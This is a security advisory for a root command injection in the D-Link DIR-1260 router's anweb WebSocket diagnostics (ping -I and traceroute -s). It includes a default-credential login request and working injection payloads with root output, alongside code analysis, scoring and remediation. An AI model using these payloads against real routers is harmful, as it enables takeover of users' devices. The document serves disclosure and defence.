# D-Link DIR-1260 anweb sysutils Command Injection

## — Assigned CVE-2026-156215 (same source code as CVE-2026-135788)

> **English** | [中文](README_zh.md)

> **This vulnerability has been assigned its own CVE: CVE-2026-156215** (VulDB, VDB-461983, published 2026-12-20). It shares the **same `anweb` code path** (same codebase, rebuilt per model) with CVE-2026-135788 (DIR-X1860, 2026-11-24) and CVE-2026-138102 (DIR-620S, 2026-11-29). This document records the verification and reproduction on **DIR-1260 4.5.2 (NON4RU)** and explains the same-source relationship to those CVEs.

| Item | Content |
|---|---|
| Vulnerability | `anweb` `sysutils` command injection (unvalidated ping `-I` / traceroute `-s`) |
| Model in this document | D-Link DIR-1260 4.5.2 (`DIR_1260_MT7621D_NON4RU`, build 2026-06-19) |
| CVE for this document | **CVE-2026-156215** (VulDB, VDB-461983, 2026-12-20) |
| Same-source CVEs | CVE-2026-135788 (DIR-X1860 4.5.2); CVE-2026-138102 (DIR-620S 4.0.2) |
| Positioning | Assigned its own CVE; same source code as CVE-2026-135788 (same anweb codebase, different model) |
| Verification | FirmAE + `qemu-system-mipsel` full-system emulation, `uid=0(root)` |
| CVSS | 9.9 Critical (CVSS 3.1) / 9.4 (CVSS 4.0) |

---

## Affected Versions

| Version | Status | Verification |
|---|---|---|
| **4.5.2** (`DIR_1260_MT7621D_NON4RU`, 2026-06-19) | **Affected** | Dynamic verification: `uid=0(root)` |
| 4.0.7 (`DIR_1260_MT7621D`, 2026-02-20) | Not verified | Not tested; likely the same code, unconfirmed |
| 4.0.1 (`DIR_1260_MT7621D`, 2021-08-13) | Not verified | Not tested; likely the same code, unconfirmed |

Only **4.5.2 NON4RU** was dynamically verified. Lower versions were not individually confirmed; do not expand the affected range based on this document.

Firmware information:

| Version | SHA-256 |
|---|---|
| 4.5.2 NON4RU | `a7455b914543860feb722b982a7afc510d3857575acace4774b7801cd037e3a3` |

- File: `DIR_1260_MT7621D_NON4RU_4.5.2_release.bin`
- Size: 15,054,697 bytes
- Source: <https://ftp.dlink.ru/pub/Router/DIR-1260/Firmware/>
- Component: `/usr/sbin/anweb`
- anweb MD5: `34681cbe17522629f0ac012d14e7f62d`
- anweb size: 196,948 bytes

---

## Vulnerability Details

D-Link's `anweb` web-management service exposes network diagnostics (ping / traceroute / iperf) over the WebSocket endpoint `/websocket`, using a `sysutils:` message prefix.

The two functions that handle traceroute and ping, `action_traceroute` and `action_ping`, each implement a pair of loops: one **validates user-supplied parameters**, the other **builds the final command-line string**. The two loops do not cover the same parameter set — the validation loop covers the numeric options but omits the "source address / source interface" options:

| Handler | Address | Validated parameters | Omitted parameter |
|---|---|---|---|
| `action_ping` | `0x00421af0` | `host`, `action`, `-c`, `-s`, `-W` | **`-I`** |
| `action_traceroute` | `0x00422120` | `host`, `action`, `-q`, `-m`, `-w` | **`-s`** |

The omitted parameter values are passed through the **zero-filtering** string concatenation function `str_add_with_end` (`0x00407000`) as `" -X " + raw value` and appended directly to the command line, which is finally executed by `action_work_handler` (`0x00421880`):

```c
snprintf(buf, strlen(cmd) + 0x1c, "%s%s", "unset DEUTERON_SERVICE_ID; ", cmd);
popen(buf, "r");        /* -> /bin/sh -c, executed as root */
```

`popen` is the only call site in the entire `anweb` binary. Command output is wrapped line by line as `{"message":"<line>"}` and streamed back over the same WebSocket, forming an **interactive command channel with output**.

### Uniqueness of the Call Chain

Every reference was verified at the binary level; there is exactly one path to this `popen`:

```text
websocket_data_handler  @0x00420f54
  └→ action_handler     @0x00421260   (referenced only once in the binary, at 0x0042118c)
       ├→ check_auth()                  ← authentication check
       └→ action_ping / action_traceroute / action_iperf
            └→ action_work_handler      (referenced only by the 3 functions above)
                 └→ popen()             (only call site in the binary)
```

No other HTTP endpoint or alternative entry point can reach `popen` while bypassing `check_auth`.

### These Are Official Protocol Fields

The vendor's own web frontend confirms that `-s` and `-I` are real protocol fields, not dead code:

```javascript
/* srv/anweb/apps/admin/pages/system/traceroute/dsysinit/index.js */
if (params.ipAddress) load.params["-s"] = params.ipAddress;

/* srv/anweb/apps/admin/pages/system/ping/dsysinit/index.js */
if (params.ipAddress) load.params["-I"] = params.ipAddress;
```

The frontend takes the value from the device's own IP drop-down list; the backend never validates that value.

---

## Preconditions

1. **A valid administrator session**: the `DMSD-Access-Token` cookie issued by `POST /login?`.
   - Factory firmware accepts the default credential `admin`/`admin`; whether this holds in a real deployment depends on whether the user changed the password.
   - Even if the password has been changed, this remains a valid **post-authentication** command injection.
2. **WebSocket reachability**: by default the web management interface is LAN-only; if remote management is enabled or port forwarding is configured, it is reachable from the WAN.
3. **A single WebSocket message must be ≤128 bytes**: `websocket_data_handler` contains `if (0x80 < len) return 0;`. Longer messages are silently dropped, which looks like an "injection failure".

---

## Reproduction Steps

Environment: FirmAE + `qemu-system-mipsel` (malta) booting the vendor firmware. After full boot, `anweb -m 80 -i 81`, `deuteron` (dmsd), `d_init`, `dnsmasq`, and other processes run normally; the guest `br0 = 192.168.0.1`.

### Step 1: Log In and Obtain a Session Token

```http
POST /login?
Content-Type: application/json

{"login":"admin","password":"admin","staysigned":false}
```

Response:

```json
{"id":1,"result":{"Status":0,"AccessTimeout":300,
  "AccessToken":"<LAB_ACCESS_TOKEN>",
  "RefreshToken":"..."}}
```

### Step 2: Open the WebSocket

Connect to `ws://192.168.0.1/websocket` with:

```text
Cookie: DMSD-Access-Token=<LAB_ACCESS_TOKEN>
```

After the handshake, send `init 1`, then send `sysutils:<JSON>`.

### Step 3: Control Group — a Validated Parameter

Send the same injection payload through the validated `-c` option:

```text
sysutils:{"method":"ping","params":{"host":"127.0.0.1","-c":";echo PWNED"}}
```

Response:

```json
{"error":{"message":"incorrect_params"}}
```

`-c` is rejected by the `is_numeric` check.

### Step 4: Inject Through traceroute `-s`

```text
sysutils:{"method":"traceroute","params":{"host":"127.0.0.1","-s":";id"}}
```

Response:

```json
{"method":"traceroute","result":{"message":"uid=0(root) gid=0(root) groups=0(root)\n"}}
```

### Step 5: Inject Through ping `-I`

```text
sysutils:{"method":"ping","params":{"host":"127.0.0.1","-I":";id"}}
```

Response:

```json
{"method":"ping","result":{"message":"uid=0(root) gid=0(root) groups=0(root)\n"}}
```

### Step 6: Write a File to Confirm the Execution Identity

```text
sysutils:{"method":"traceroute","params":{"host":"127.0.0.1","-s":";touch /tmp/PWNED_E2E"}}
sysutils:{"method":"traceroute","params":{"host":"127.0.0.1","-s":";ls -l /tmp/PWNED_E2E"}}
```

Response:

```text
-rw-r--r--    1 root     root             0 /tmp/PWNED_E2E
```

The owner is `root:root`, proving that the command runs as root.

### Key Comparison

| Parameter | Result | Explanation |
|---|---|---|
| `-c` → `;echo PWNED` | `incorrect_params` | Validated; the payload is blocked |
| `-s` → `;id` | `uid=0(root)` | Not validated; the command executes |
| `-I` → `;id` | `uid=0(root)` | Not validated; the command executes |

The same `;...` payload is rejected on `-c` but executes on `-s`/`-I` — this is exactly the "incomplete validation list" root cause, not "the server runs every command anyway".

> This document contains the complete requests and output; the one-shot scripts and step-by-step notes remain in the lab environment and are not published with this repository.

---

## Code Analysis

### Validation Sets in `action_ping` and `action_traceroute`

Both functions use a "validate first, concatenate later" structure, but the two loops do not cover the same parameter set. `action_ping` is shown below (pseudocode):

```c
/* (1) validation loop: only covers host / action / -c / -s / -W */
for (i = 0; i < n; i++) {
    if (!strcmp(key[i], "host"))    { /* is_valid_host */ }
    else if (!strcmp(key[i], "action")) { /* ... */ }
    else if (!strcmp(key[i], "-c")) { /* is_numeric */ }
    else if (!strcmp(key[i], "-s")) { /* is_numeric */ }
    else if (!strcmp(key[i], "-W")) { /* is_numeric */ }
    /* no "-I" branch */
}

/* (2) concatenation loop: appends every request key/value to the command line */
for (i = 0; i < n; i++)
    str_add_with_end(cmd, key[i], val[i]);   /* " -I " + raw value */
```

`action_traceroute` is the same: its validation loop covers `host` / `action` / `-q` / `-m` / `-w` and has no `-s` branch, while the concatenation loop still appends `-s`.

### Final Execution Point

```c
snprintf(buf, strlen(cmd) + 0x1c, "%s%s", "unset DEUTERON_SERVICE_ID; ", cmd);
popen(buf, "r");
```

`popen` is equivalent to `/bin/sh -c <buf>`, so a `;` in `-s` / `-I` terminates the original diagnostic command and executes arbitrary trailing commands.

### Authentication Check

Before handling a `sysutils:` request, `action_handler` calls `check_auth(get_dmsd_context(conn, 1))`:

- `get_dmsd_context` reads the `Cookie` header, extracts `DMSD-Access-Token`, and establishes a backend session via `d_jrpcapi_set_auth`;
- `check_auth` then queries the configuration item `Device.Users.CurrentUser` through that session and allows the request only when it returns a non-empty string; otherwise it returns `{"error":{"message":"auth_error"}}`.

This is therefore a **post-authentication** command injection; the default credential only lowers the bar for obtaining a session, and is not the root cause.

---

## Impact

- **Privileges**: an attacker with an administrator session can execute arbitrary system commands as root.
- **Confidentiality**: can read `/etc/shadow`, device configuration, accounts, Wi-Fi passwords, VPN keys, etc.
- **Integrity**: can modify network configuration, write files, install persistence, or replace firmware.
- **Availability**: can kill processes, reboot the device, disrupt services, or brick it.
- **Lateral movement**: can use the device as a pivot inside the LAN.

On devices where the factory default `admin`/`admin` is still valid, the precondition effectively reduces to "can reach the management interface", and the risk approaches unauthenticated remote command execution.

---

## CVSS v3.1

Consistent with CVE-2026-135788:

```text
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H
Base Score: 9.9 (Critical)
```

CVSS 4.0:

```text
CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H
Base Score: 9.4 (Critical)
```

| Metric | Value | Explanation |
|---|---|---|
| AV | N | The web management interface is network-reachable (LAN by default; WAN when remote management / port forwarding is enabled) |
| AC | L | A single WebSocket message triggers it; no race condition |
| PR | L | Requires an administrator session; the factory default credential makes this a low bar |
| UI | N | No user interaction |
| S | C | The command executed inside `anweb` runs as root and affects the entire device OS, beyond the security scope of the web component |
| C / I / A | H / H / H | Root command execution |

Notes:

- If one insists that `anweb` and the device OS belong to the same security scope, `S:U` yields **8.8**; however, the related CVE-2026-135788 uses `S:C` / 9.9, and this document aligns with it.
- If the factory default credential is treated as "unauthenticated" (`PR:N`), the score is **10.0** with `S:C` and **9.8** with `S:U`; this document does not use that framing and still scores it as post-auth `PR:L` / `S:C` = 9.9.

---

## Disclosure Status and Positioning of This Document

| Date | Event |
|---|---|
| 2026-10-13 | Independent reproduction completed on DIR-1260 4.5.2 NON4RU |
| 2026-10-17 | Public DIR-X1860 write-up for the same code path (not by this document's author) |
| 2026-11-24 | CVE-2026-135788 published (VulDB CNA, VDB-442751) |
| 2026-11-29 | CVE-2026-138102 published (DIR-620S, same anweb family) |
| 2026-12-19 | DIR-1260 reproduction submitted to VulDB (Submit #1140144) |
| 2026-12-20 | **CVE-2026-156215 published** (VulDB, VDB-461983) |

This vulnerability has been assigned its own ID, **CVE-2026-156215**. It shares the same `anweb` code path as CVE-2026-135788; this document provides independent verification evidence for DIR-1260 while stating that same-source relationship accurately.

DIR-1260 is EOL:

- Global: end of support 2024-03-31;
- China: end of service 2021-02-10;
- The Russian region still publishes 4.5.x firmware (the 4.5.2 used here comes from D-Link's Russian mirror).

Vendor remediation is therefore unlikely; treat the device as end-of-support (isolate, replace).

---

## Relationship to Public Vulnerabilities

| CVE | Model / Version | Component / Parameter | Relationship to This Document |
|---|---|---|---|
| **This vulnerability (CVE-2026-156215)** | DIR-1260 4.5.0 / 4.5.1 / 4.5.2 | `anweb` `action_ping`/`action_traceroute`, `-I` / `-s` | **Subject of this document**; same source code as CVE-2026-135788, separate ID |
| **CVE-2026-135788** | DIR-X1860 4.5.2 | `anweb` `sysutils`, `-I` / `-s` | **Same source code**; same `anweb` codebase, different model |
| **CVE-2026-138102** | DIR-620S 4.0.2 | `anweb` Diagnostic Handler, parameter `I` | Same anweb family; different model/version |
| CVE-2022-50596 | DIR-1260 ≤ v1.20B05 | `GetDeviceSettings` `SetDest` / `Dest` / `Target` | Same model, but different component, entry point, and root cause |
| CVE-2023-44415 | DIR-1260 / DIR-2150 | Telnet CLI command injection | Different entry point (TCP 23), different component |
| CVE-2026-4627 | DIR-825 / DIR-825R | `libdeuteron_modules.so` NTP handling | Same deuteron platform, different component/function |

Conclusion: **the issue on DIR-1260 shares the same `anweb` code path as CVE-2026-135788** (same codebase, rebuilt per model). VulDB assigned them separate IDs, CVE-2026-156215 and CVE-2026-135788; the value of this document is independent verification evidence on the DIR-1260 model.

### Same-Code Determination: Binary Comparison

To confirm "same code, but not the same binary", anweb was extracted from the public DIR-X1860 4.5.2 firmware and compared with DIR-1260 4.5.2:

| | DIR-1260 4.5.2 | DIR-X1860 4.5.2 |
|---|---|---|
| anweb MD5 | `34681cbe17522629f0ac012d14e7f62d` | `fb34cdc58de9a93313a3e709372f2a26` |
| Size | 196,948 B | 198,160 B |
| `action_ping` size | 1584 B | 1544 B |
| `action_traceroute` size | 1584 B | 1544 B |
| `action_work_handler` size | 612 B | 608 B |
| `action_handler` size | 872 B | 868 B |
| `sysutils:` / ` -I ` / ` -s ` / `is_numeric` / `incorrect_params` / `unset DEUTERON_SERVICE_ID` | All present | All present |

Conclusion: not the same binary, but the same `anweb` codebase and the same vulnerable path, rebuilt per model with only tens of bytes of difference in function sizes. This is consistent with VulDB assigning two IDs, CVE-2026-156215 (DIR-1260) and CVE-2026-135788 (DIR-X1860): the two firmwares share the vulnerable code but are different models.

---

## Remediation

1. **Complete the validation set**: add validation for `-I` in `action_ping` and for `-s` in `action_traceroute`, reusing the existing `is_valid_host` (allowlist `[A-Za-z0-9._-]`).
2. **Use allowlist-based parameter handling**: do not rely on enumerating "parameters that need validation"; apply validation uniformly to every parameter that is concatenated into a command line, so future options cannot be missed.
3. **Eliminate the shell call**: use `execve` with an argument vector to remove the command-injection surface entirely, instead of continuing to concatenate strings.
4. **Reduce privileges**: `anweb` runs as root; lower the daemon's privileges and move network diagnostics to a least-privilege helper process.
5. **At the device level**: DIR-1260 is EOL and no official fix can be expected; isolate the management interface, disable remote management, and replace the device.

---

## Key Program Addresses

The addresses below are based on `anweb` from `DIR_1260_MT7621D_NON4RU_4.5.2` (MD5 `34681cbe17522629f0ac012d14e7f62d`).

| Address | Object | Description |
|---|---|---|
| `0x00420e1c` | `websocket_connect_handler` | WebSocket connection handler |
| `0x00420f54` | `websocket_data_handler` | Data-frame handler; contains `if (0x80 < len) return 0;` |
| `0x00421260` | `action_handler` | `sysutils:` dispatch; calls `check_auth` |
| `0x0040e14c` | `check_auth` | Authentication check |
| `0x00421af0` | `action_ping` | ping handler; missing `-I` validation |
| `0x00422120` | `action_traceroute` | traceroute handler; missing `-s` validation |
| `0x004227a8` | `action_iperf` | iperf handler |
| `0x00421880` | `action_work_handler` | Command execution wrapper |
| `0x00421934` | `action_work_handler+0xB4` | `popen` call site |
| `0x00407000` | `str_add_with_end` | Unfiltered string concatenation |
| `0x004215d0` | `is_valid_host` | Hostname allowlist validation |
| `0x0042ba14` | String `-I` | ping parameter name |
| `0x0042b9e0` | String `-s` | traceroute parameter name |
| `0x0042ba18` | String ` -I ` | Concatenation prefix |
| `0x0042ba04` | String ` -s ` | Concatenation prefix |

---

## References

- CVE-2026-156215 (this document, VulDB VDB-461983): <https://vuldb.com/vuln/461983>
- Official CVE record: <https://www.cve.org/CVERecord?id=CVE-2026-156215>
- NVD: <https://nvd.nist.gov/vuln/detail/CVE-2026-156215>
- CVE-2026-135788 (DIR-X1860, same source code): <https://vuldb.com/vuln/442751>
- DIR-1260 firmware source: <https://ftp.dlink.ru/pub/Router/DIR-1260/Firmware/>
